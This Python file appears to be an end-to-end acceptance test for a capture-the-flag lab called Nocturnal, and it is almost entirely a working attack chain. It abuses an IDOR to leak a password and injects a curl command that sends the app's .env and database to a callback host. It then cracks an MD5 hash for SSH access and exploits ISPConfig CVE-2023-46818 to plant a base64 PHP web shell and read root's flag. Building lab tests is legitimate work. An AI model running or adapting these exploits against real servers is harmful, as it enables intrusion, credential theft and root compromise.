#!/usr/bin/env python3
"""Network-only acceptance test for the Nocturnal single-target Lab."""
from __future__ import annotations

import base64
import hashlib
import http.server
import io
import os
import re
import socket
import sqlite3
import subprocess
import tempfile
import threading
import time
import zipfile
from pathlib import Path
import xml.etree.ElementTree as ET

import requests

TARGET_HOST = os.environ.get("TARGET", "nocturnal.htb")
TARGET = socket.gethostbyname(TARGET_HOST)
BASE = "http://" + TARGET
CALLBACK = "http://nocturnal-attacker:8000"
EXPECTED = {
    "web_idor": os.environ["EXPECTED_WEB_IDOR"],
    "web_rce": os.environ["EXPECTED_WEB_RCE"],
    "user": os.environ["EXPECTED_USER"],
    "root": os.environ["EXPECTED_ROOT"],
}
CHALLENGE_MODE = os.environ.get("CHALLENGE_MODE", "root")
if CHALLENGE_MODE not in {"web_idor", "web_rce", "user", "root"}:
    raise SystemExit("CHALLENGE_MODE must be web_idor, web_rce, user or root")
CAPTURE = {}
EVENTS = {}
LOCK = threading.Lock()

class CaptureHandler(http.server.BaseHTTPRequestHandler):
    def do_POST(self):
        size = int(self.headers.get("Content-Length", "0"))
        body = self.rfile.read(size)
        with LOCK:
            CAPTURE[self.path] = body
            event = EVENTS.get(self.path)
            if event:
                event.set()
        self.send_response(200)
        self.send_header("Content-Length", "2")
        self.end_headers()
        self.wfile.write(b"ok")

    def log_message(self, fmt, *args):
        return

def start_capture():
    server = http.server.ThreadingHTTPServer(("0.0.0.0", 8000), CaptureHandler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    return server

def wait_capture(path: str, timeout: int = 20) -> bytes:
    event = EVENTS.setdefault(path, threading.Event())
    if not event.wait(timeout):
        raise RuntimeError("target did not deliver callback for " + path)
    with LOCK:
        return CAPTURE[path]

def extract_odt_text(data: bytes) -> str:
    with zipfile.ZipFile(io.BytesIO(data)) as archive:
        xml = archive.read("content.xml")
    root = ET.fromstring(xml)
    return "\n".join(part for part in root.itertext() if part.strip())

def register_and_upload():
    learner = requests.Session()
    response = learner.post(
        BASE + "/register.php",
        data={"username": "e2e_learner", "password": "E2E-Temporary-Password"},
        timeout=20,
    )
    if response.status_code not in (200, 302) or not response.url.endswith("/upload.php"):
        raise RuntimeError("normal registration did not reach the upload workflow")

    upload = learner.post(
        BASE + "/upload.php",
        files={"document": ("probe.pdf", b"%PDF-1.4\nNocturnal E2E upload\n", "application/pdf")},
        timeout=20,
    )
    if "Upload complete" not in upload.text:
        raise RuntimeError("normal document upload failed")
    own_file = learner.get(
        BASE + "/view.php",
        params={"username": "e2e_learner", "file": "probe.pdf"},
        timeout=20,
    )
    if b"Nocturnal E2E upload" not in own_file.content:
        raise RuntimeError("the normal owner file-view path failed")

    # A real document manager must list metadata, replace a same-named upload
    # without duplicate SQLite rows, and delete only the owning user's files.
    library = learner.get(BASE + "/upload.php", timeout=20)
    if "Document library" not in library.text or "probe.pdf" not in library.text:
        raise RuntimeError("The document dashboard is not backed by uploaded data")
    token = re.search(r'name="token" value="([0-9a-f]{32})"', library.text)
    file_id = re.search(r'name="id" value="(\d+)"', library.text)
    if not token or not file_id:
        raise RuntimeError("The file manager has no functional owner-scoped delete action")
    denied = learner.post(BASE + "/delete.php",
                          data={"id": file_id.group(1), "token": "not-the-token"},
                          timeout=20)
    if denied.status_code != 403:
        raise RuntimeError("An invalid file deletion token was accepted")
    replacement = learner.post(
        BASE + "/upload.php",
        files={"document": ("probe.pdf", b"%PDF-1.4\nNocturnal updated document\n", "application/pdf")},
        timeout=20,
    )
    if "Existing document replaced." not in replacement.text:
        raise RuntimeError("Uploading the same filename did not update existing document metadata")
    refreshed = learner.get(BASE + "/upload.php", timeout=20)
    count = len(re.findall(r'class="document-row" data-file="probe\.pdf"', refreshed.text))
    if count != 1:
        raise RuntimeError(f"Same-name upload duplicated the file manager record ({count})")
    updated_file = learner.get(BASE + "/view.php",
                               params={"username": "e2e_learner", "file": "probe.pdf"},
                               timeout=20)
    if b"Nocturnal updated document" not in updated_file.content:
        raise RuntimeError("Replaced document cannot be retrieved")
    removed = learner.post(BASE + "/delete.php",
                           data={"id": file_id.group(1), "token": token.group(1)},
                           timeout=20)
    if "Document removed" not in removed.text:
        raise RuntimeError("Owner could not delete their own uploaded document")
    after_delete = learner.get(BASE + "/view.php",
                               params={"username": "e2e_learner", "file": "probe.pdf"},
                               timeout=20)
    if "File does not exist." not in after_delete.text:
        raise RuntimeError("Deleted document remains publicly accessible")
    print("PASS: real file listing, metadata, replacement and owner-scoped deletion", flush=True)

    # The published limit is 24 MiB. Exercise one byte above the boundary
    # through the real Nginx -> PHP-FPM upload path.
    oversized = learner.post(
        BASE + "/upload.php",
        files={"document": ("oversized.pdf", b"X" * (24 * 1024 * 1024 + 1), "application/pdf")},
        timeout=45,
    )
    if "Document too large. The limit is 24 MB." not in oversized.text:
        raise RuntimeError("24 MiB + 1 byte upload was not rejected with the documented limit")
    print("PASS: upload size boundary rejects 24 MiB + 1 byte", flush=True)

    unknown = requests.get(
        BASE + "/view.php",
        params={"username": "definitely_missing_user", "file": "missing.pdf"},
        allow_redirects=False,
        timeout=20,
    )
    known_empty = requests.get(
        BASE + "/view.php",
        params={"username": "tobias", "file": "missing.pdf"},
        allow_redirects=False,
        timeout=20,
    )
    if unknown.status_code != 200 or b"User not found" not in unknown.content:
        raise RuntimeError("unknown-user response did not match the expected oracle")
    if known_empty.status_code != 200 or b"File does not exist." not in known_empty.content:
        raise RuntimeError("known-user / missing-file response did not match the expected oracle")

    leaked = requests.get(
        BASE + "/view.php",
        params={"username": "amanda", "file": "privacy.odt"},
        timeout=20,
    )
    if leaked.status_code != 200 or not leaked.content.startswith(b"PK"):
        raise RuntimeError("Amanda's ODT document was not disclosed through the IDOR")
    text = extract_odt_text(leaked.content)
    password_match = re.search(r"temporary application password is:\s*(\S+)", text, re.I)
    flag_match = re.search(r"TTP\{[a-z2-7]{16}\}", text)
    if not password_match or not flag_match:
        raise RuntimeError("the leaked ODT did not contain the expected credential and Flag")
    if flag_match.group(0) != EXPECTED["web_idor"]:
        raise RuntimeError("the IDOR document returned the wrong versioned Flag")
    print("PASS: normal registration/upload, username oracle, unauthenticated IDOR and exact Web Flag", flush=True)
    if CHALLENGE_MODE == "web_idor":
        print("PASS: Nocturnal File Access focused Challenge completed from a clean instance", flush=True)
        return None

    admin = requests.Session()
    login = admin.post(
        BASE + "/login.php",
        data={"username": "amanda", "password": password_match.group(1)},
        allow_redirects=True,
        timeout=20,
    )
    if not login.url.endswith("/admin.php") or "Administration" not in login.text:
        raise RuntimeError("the leaked administrator credential did not open the admin panel")
    source = admin.get(BASE + "/admin.php?source=1", timeout=20)
    if "cleanEntry" not in source.text or "backup_" not in source.text:
        raise RuntimeError("the administrator source viewer did not expose the backup implementation")

    return admin

def command_injection_exfil(admin: requests.Session, remote_path: str, callback_path: str):
    EVENTS[callback_path] = threading.Event()
    injected = (
        "\ncurl\t-fsS\t-X\tPOST\t--data-binary\t@" + remote_path
        + "\t" + CALLBACK + callback_path
    )
    response = admin.post(
        BASE + "/admin.php",
        data={"password": injected, "backup": "1"},
        timeout=20,
    )
    if response.status_code != 200 or "Backup job started" not in response.text:
        raise RuntimeError("backup form did not accept the newline/tab test input")
    return wait_capture(callback_path)

def crack_md5(digest: str) -> str:
    wordlist = Path(__file__).with_name("password-candidates.txt")
    if not wordlist.is_file():
        raise RuntimeError("the independent attacker wordlist is missing")
    for candidate in wordlist.read_text(encoding="utf-8").splitlines():
        candidate = candidate.strip()
        if candidate and hashlib.md5(candidate.encode("utf-8")).hexdigest() == digest.lower():
            return candidate
    raise RuntimeError("the Tobias MD5 hash was not recovered from the independent attacker wordlist")

def ssh_options():
    return [
        "-o", "StrictHostKeyChecking=no",
        "-o", "UserKnownHostsFile=/dev/null",
        "-o", "PreferredAuthentications=password",
        "-o", "PubkeyAuthentication=no",
        "-o", "ConnectTimeout=10",
        "-o", "LogLevel=ERROR",
    ]

def ssh_run(password: str, command: str) -> str:
    result = subprocess.run(
        ["sshpass", "-p", password, "ssh", *ssh_options(), "tobias@" + TARGET, command],
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True,
        timeout=40,
    )
    if result.returncode != 0:
        raise RuntimeError("SSH command failed: " + result.stderr[-1200:])
    return result.stdout

def wait_tunnel(process: subprocess.Popen, port: int):
    for _ in range(50):
        if process.poll() is not None:
            raise RuntimeError("SSH tunnel exited before the internal panel became reachable")
        try:
            with socket.create_connection(("127.0.0.1", port), timeout=1):
                return
        except OSError:
            time.sleep(0.4)
    raise RuntimeError("ISPConfig did not become reachable through the SSH tunnel")

def exploit_ispconfig(password: str) -> str:
    base = "http://127.0.0.1:18080/"
    session = requests.Session()
    login = session.post(
        base + "login/",
        data={"username": "admin", "password": password, "s_mod": "login"},
        allow_redirects=True,
        timeout=30,
    )
    if "Username or Password wrong" in login.text:
        raise RuntimeError("ISPConfig rejected the recovered administrator credential")

    # ISPConfig validates language file names against an alphabetic-only pattern.
    lang_file = "nocturnalci.lng"
    edit = session.post(
        base + "admin/language_edit.php",
        data={"lang": "en", "module": "help", "lang_file": lang_file},
        timeout=30,
    )
    csrf_id = re.search(r'_csrf_id" value="([^"]+)"', edit.text)
    csrf_key = re.search(r'_csrf_key" value="([^"]+)"', edit.text)
    if not csrf_id or not csrf_key:
        title_match = re.search(r"<title[^>]*>(.*?)</title>", edit.text, re.I | re.S)
        title = re.sub(r"\\s+", " ", title_match.group(1)).strip() if title_match else "(none)"
        visible = re.sub(r"(?is)<script.*?</script>|<style.*?</style>", "", edit.text)
        visible = re.sub(r"(?s)<[^>]+>", " ", visible)
        excerpt = re.sub(r"\\s+", " ", visible)[:240]
        raise RuntimeError(
            "ISPConfig editor CSRF missing: "
            + "login_status=" + str(login.status_code)
            + " login_url=" + login.url
            + " cookie_names=" + repr(list(session.cookies.keys()))
            + " editor_status=" + str(edit.status_code)
            + " editor_url=" + edit.url
            + " title=" + repr(title)
            + " body_excerpt=" + repr(excerpt)
        )

    shell = b"<?php print('____'); passthru(base64_decode($_SERVER['HTTP_C'])); print('____'); ?>"
    shell_b64 = base64.b64encode(shell).decode("ascii")
    injection = "'];file_put_contents('sh.php',base64_decode('" + shell_b64 + "'));die;#"
    injected = session.post(
        base + "admin/language_edit.php",
        data={
            "lang": "en",
            "module": "help",
            "lang_file": lang_file,
            "_csrf_id": csrf_id.group(1),
            "_csrf_key": csrf_key.group(1),
            "records[\\]": injection,
        },
        timeout=30,
    )
    if injected.status_code != 200:
        raise RuntimeError("ISPConfig rejected the language-editor injection request")

    command = "id -u; id; cat /root/root.txt"
    response = session.get(
        base + "admin/sh.php",
        headers={"C": base64.b64encode(command.encode("utf-8")).decode("ascii")},
        timeout=30,
    )
    output = re.search(r"____(.*?)____", response.text, re.S)
    if not output:
        raise RuntimeError("the injected ISPConfig PHP shell did not execute")
    return output.group(1)

def main():
    print(f"INFO: public HTTP entry uses literal target IP {TARGET}:80", flush=True)
    capture_server = start_capture()
    tunnel = None
    try:
        admin = register_and_upload()
        if CHALLENGE_MODE == "web_idor":
            return

        web_flag = command_injection_exfil(
            admin,
            "/var/www/nocturnal/flags/web-rce.txt",
            "/web-rce",
        ).decode("utf-8", "replace").strip()
        if web_flag != EXPECTED["web_rce"]:
            raise RuntimeError("the www-data command-injection stage returned the wrong Flag")
        print("PASS: admin source review, backup newline/tab command injection and exact www-data Flag", flush=True)
        if CHALLENGE_MODE == "web_rce":
            print("PASS: Nocturnal Backup focused Challenge completed from a clean instance", flush=True)
            return

        env_data = command_injection_exfil(
            admin,
            "/var/www/nocturnal/.env",
            "/env",
        ).decode("utf-8", "replace")
        if "DB_PATH=/var/www/nocturnal_database/nocturnal_database.db" not in env_data:
            raise RuntimeError("the command injection did not disclose the real application .env")

        database_bytes = command_injection_exfil(
            admin,
            "/var/www/nocturnal_database/nocturnal_database.db",
            "/database",
        )
        with tempfile.NamedTemporaryFile(prefix="nocturnal-db-", suffix=".sqlite") as temp:
            temp.write(database_bytes)
            temp.flush()
            connection = sqlite3.connect(temp.name)
            row = connection.execute(
                "SELECT password FROM users WHERE username='tobias'"
            ).fetchone()
            connection.close()
        if not row:
            raise RuntimeError("the SQLite users table did not contain Tobias")
        tobias_password = crack_md5(row[0])

        identity = ssh_run(tobias_password, "id -u && id -nG")
        if not identity.startswith("1000\n"):
            raise RuntimeError("SSH did not authenticate as the intended Tobias user")
        user_output = ssh_run(tobias_password, "cat /home/tobias/user.txt").strip()
        if user_output != EXPECTED["user"]:
            raise RuntimeError("SSH returned the wrong versioned User Flag")
        root_boundary = ssh_run(
            tobias_password,
            "test ! -r /root/root.txt && test ! -r /root/.ssh/id_rsa",
        )
        if root_boundary.strip():
            raise RuntimeError("the Tobias account unexpectedly read a Root-only file")
        print("PASS: newline/tab command injection, www-data Flag, .env/SQLite recovery, SSH User Flag and Root-file denial", flush=True)
        if CHALLENGE_MODE == "user":
            print("PASS: Nocturnal SSH focused Challenge completed from a clean instance", flush=True)
            return

        try:
            with socket.create_connection((TARGET, 8080), timeout=2):
                raise RuntimeError("ISPConfig TCP/8080 is exposed directly instead of loopback-only")
        except OSError:
            pass

        tunnel = subprocess.Popen(
            [
                "sshpass", "-p", tobias_password, "ssh",
                *ssh_options(),
                "-N", "-L", "127.0.0.1:18080:127.0.0.1:8080",
                "tobias@" + TARGET,
            ],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
        wait_tunnel(tunnel, 18080)
        root_output = exploit_ispconfig(tobias_password)
        if not re.search(r"(?m)^0$", root_output) or EXPECTED["root"] not in root_output:
            evidence = root_output.splitlines()
            raise RuntimeError(
                "CVE-2023-46818 did not return Root Flag as UID 0: "
                + "uid_line=" + repr(evidence[0][:80] if evidence else "")
                + " id_line=" + repr(evidence[1][:180] if len(evidence) > 1 else "")
                + " exact_root_flag=" + repr(EXPECTED["root"] in root_output)
            )
        print("PASS: loopback-only ISPConfig through SSH tunnel, real CVE-2023-46818, exact Root Flag as root")
        print("PASS: all four Nocturnal Flags match the release Manifest", flush=True)
        print("PASS: Nocturnal ISPConfig focused Challenge completed from a clean instance", flush=True)
    finally:
        if tunnel is not None:
            tunnel.terminate()
            try:
                tunnel.wait(timeout=5)
            except subprocess.TimeoutExpired:
                tunnel.kill()
        capture_server.shutdown()
        capture_server.server_close()

if __name__ == "__main__":
    main()
